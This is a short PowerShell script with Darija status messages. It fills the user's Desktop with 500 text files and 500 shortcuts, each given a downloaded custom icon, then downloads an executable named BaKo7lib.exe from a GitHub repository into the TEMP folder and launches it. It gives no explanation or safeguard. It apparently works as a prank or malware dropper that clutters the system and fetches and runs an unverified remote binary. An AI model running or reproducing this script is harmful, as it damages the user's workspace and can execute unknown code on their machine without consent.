
$desktop = [Environment]::GetFolderPath("Desktop")
$exe = "$env:TEMP\BaKo7lib.exe"
$ico = "$env:TEMP\bako7lib.ico"

$icoUrl = "https://github.com/BaKo7lib/BaKo7lib/raw/refs/heads/main/bako7lib.ico"
$exeUrl = "https://github.com/BaKo7lib/BaKo7lib/raw/refs/heads/main/BaKo7lib.exe"

try {
    Write-Host "lahdha hay 9a3da tetsab..." -ForegroundColor Cyan
    Invoke-WebRequest -Uri $icoUrl -OutFile $ico -ErrorAction Stop

    $shell = New-Object -ComObject WScript.Shell

    for ($i = 1; $i -le 500; $i++) {
        $txt = Join-Path $desktop "BaKo7lib$i.txt"
        $lnk = Join-Path $desktop "BaKo7lib$i.lnk"

        Set-Content -Path $txt -Value "BaKo7lib" -Force

        $shortcut = $shell.CreateShortcut($lnk)
        $shortcut.TargetPath = "$env:WINDIR\System32\notepad.exe"
        $shortcut.Arguments = "`"$txt`""
        $shortcut.IconLocation = "$ico,0"
        $shortcut.Save()
    }

    Write-Host "stana!" -ForegroundColor Green

    Write-Host "9a3da tetsablk..." -ForegroundColor Cyan
    Invoke-WebRequest -Uri $exeUrl -OutFile $exe -ErrorAction Stop

    Start-Process $exe
}
catch {
    Write-Host "Error: $($_.Exception.Message)" -ForegroundColor Red
}
